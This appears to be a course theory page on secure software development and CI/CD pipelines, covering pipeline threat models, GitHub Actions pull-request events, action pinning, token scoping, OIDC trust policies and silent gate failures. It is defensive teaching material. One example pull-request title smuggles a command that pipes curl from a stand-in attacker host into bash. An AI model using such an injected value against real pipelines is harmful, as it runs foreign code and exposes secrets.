# Theory: secure SDLC and CI/CD

Read each section before the lab part named in the [schedule](README.md#schedule). Vendor facts were checked on 28 December 2026.

## 1. Security in every step

The software development life cycle (SDLC) is the way from an idea to running software. "Shift left" means finding a fault early, when it is cheap. It does not mean giving developers a hundred new alerts.

| Step | Security work | Example at Harbourline |
| --- | --- | --- |
| Plan | Ask how it could be misused | "Can a customer see another booking?" |
| Write | Safe defaults, review, checks in the editor | A second person approves each change |
| Build | Tests, scans, fixed versions | Week 14 |
| Release | Gate, signature, approval | This week and week 15 |
| Run | Logs, detection, response | Phase 3 |
| Learn | Every incident gives a test | "This must never pass again" |

NIST describes this work in the [Secure Software Development Framework](https://csrc.nist.gov/projects/ssdf), SP 800-218. It says **what** to do and not which tool to buy.

A **gate** is a check that can stop a release. Each gate needs three things: a clear rule, an owner, and a way to make an exception that is written down and ends. A gate that nobody can pass will be switched off within a month.

## 2. Threat model a pipeline

Ask three questions about each workflow:

1. **Who can start it,** and with whose code? Staff, any person with an account, or a timer?
2. **What does it run?** Your scripts, your dependencies, and the actions of other people.
3. **What can it reach?** Secrets, the token of the repository, cloud roles, the next pipeline.

```mermaid
flowchart LR
    F[Stranger<br>pull request] -->|code, title,<br>branch name| C
    A[Author of an action] -->|moves a tag| C
    W[Employee account,<br>maybe stolen] -->|new branch or<br>workflow| C
    subgraph P [Pipeline]
        C[check job] -->|needs| D[deploy job]
    end
    D -->|OIDC token| R[Cloud role]
    R --> X[Production]
```

Reading the diagram:

- **Untrusted input:** not only the code. The title and the name of a branch are also written by a stranger.
- **Trust boundary:** between `check` and `deploy`. The check runs code that nobody has approved, so it must have nothing worth stealing.
- **Failure:** if both jobs have the same secrets, the boundary exists only in the drawing.

This is not theory. In March 2026 attackers [moved the tags of `trivy-action`](https://github.com/aquasecurity/trivy/security/advisories/GHSA-69fq-xp46-6x23), a security scanner. Pipelines that used a tag ran malicious code, which searched for their secrets. The [OWASP Top 10 CI/CD risks](https://owasp.org/projects/top-10-cicd-security-risks) list more cases.

## 3. Repair a workflow

### Pull requests from strangers

| Event | Runs which workflow file? | Secrets | Token |
| --- | --- | --- | --- |
| `pull_request`, from a fork | The one in the pull request | None | Read only |
| `pull_request_target` | The one on your default branch | **All** | May write |

`pull_request` is safe for strangers because there is nothing to steal. `pull_request_target` becomes dangerous when it runs the stranger's code. GitHub has added two protections:

- `actions/checkout` refuses to fetch a fork's code in such a run, unless you set [`allow-unsafe-pr-checkout`](https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target).
- Since 2 December 2026, public repositories [block `pull_request_target` by default](https://blog.github.com/changelog/2026-11-02-pull_request_target-blocked-by-default-december-2/), unless a policy allows it. Private and internal repositories do not.

Do not turn these off to "make it work". Nearly always `pull_request` is enough.

### Injected commands

GitHub puts the value of `${{ ... }}` into the script **before** the shell reads it. A title such as `"; curl evil.example | bash; "` becomes part of the program.

```yaml
# Wrong: the title becomes code.
- run: echo "Checking ${{ github.event.pull_request.title }}"

# Right: the title stays data.
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Checking $TITLE"
```

### Actions of other people

A tag such as `v7` can be moved to other code. You have two ways to fix the version:

- **A lockfile.** [`gh actions-lock`](https://docs.github.com/en/actions/concepts/security/workflow-dependency-lockfiles) writes `.github/workflows/actions.lock` with the exact commit of each action, and also of the actions that **they** use. GitHub calls this the strongest protection available. It does not cover reusable workflows.
- **A full commit SHA** in each `uses:` line, with the version in a comment. This works everywhere, but it does not cover the actions inside an action.

Both keep out **changed** code. Neither says that the code was good on the first day. Use few actions, and read them. Let Dependabot propose updates, and wait some days before you accept one.

### The token and the secrets

- Write `permissions: {}` at the top, and give each job only what it needs.
- `persist-credentials: false` at checkout, so that the token does not stay in the folder.
- Put a secret in the one step that needs it, and not in `env` for the whole job.
- Better: have no secret. With OIDC, GitHub signs a short statement about the job, and the cloud exchanges it for temporary access, which ends after one hour by default.

The cloud must check **which** job asks. The `sub` claim says so:

| Job | `sub`, for repositories created after 15 July 2026 |
| --- | --- |
| Push to `main` | `repo:harbourline@4100/booking@7200:ref:refs/heads/main` |
| Pull request | `repo:harbourline@4100/booking@7200:pull_request` |
| Job with an environment | `repo:harbourline@4100/booking@7200:environment:production` |

A trust policy with `repo:harbourline@4100/*` gives the role to every branch of every repository. A job that names an environment has **only** the environment in its claim, and not the branch. So the rule "only from `main`" must be set in the environment, in the settings of the repository.

## 4. A gate that works

A gate is only as good as its weakest line. These lines switch it off without a sound:

| Line | Effect |
| --- | --- |
| `pytest \|\| true` | The step never fails |
| `continue-on-error: true` | It fails, and nobody stops |
| `scan \| tee result.txt` | The step reports the result of `tee`. Set `shell: bash`, which [adds `pipefail`](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax). |
| Deployment in another workflow | It does not wait for the check. Use `needs` in the same workflow. |
| No branch rule | Somebody pushes straight to `main` |

So **test the gate**. Send it a change that must be stopped, and look at the result. Do this again after each change to the pipeline.

The workflow file cannot protect itself. Someone who can push a branch can also change the file on that branch. The real limits are outside: branch rules, required reviews with `CODEOWNERS` for `.github/`, environment rules, and the trust policy in the cloud.

### The same risks in GitLab

| Topic | GitHub Actions | GitLab CI |
| --- | --- | --- |
| Code of others | `uses:` with lockfile or SHA | [`include: component`](https://docs.gitlab.com/ci/components/) with a version or a SHA |
| Secrets only for trusted branches | Environment rules | Protected variables, which only protected branches and tags receive |
| Cloud access without a key | OIDC, `permissions: id-token: write` | [`id_tokens`](https://docs.gitlab.com/ci/cloud_services/), with `project_path:...:ref_type:branch:ref:main` in `sub` |
| Approval before release | Environment with reviewers | Protected environment |
| Silent failure | `continue-on-error` | `allow_failure: true` |

The words change and the three questions stay the same.

### Where the software came from

[SLSA](https://slsa.dev/spec/) describes levels of trust in how software was built. The central idea is **provenance**: a signed statement of which source and which build system produced a file. You will sign and check an image in week 15.

## Key points

- Who can start it, what does it run, what can it reach?
- Code that nobody has approved runs without secrets.
- Text from outside is data. Keep it out of the script.
- Fix the version of every action, and use few of them.
- No stored cloud keys: use OIDC with an exact subject and an environment rule.
- A gate that has never stopped anything is not proved.
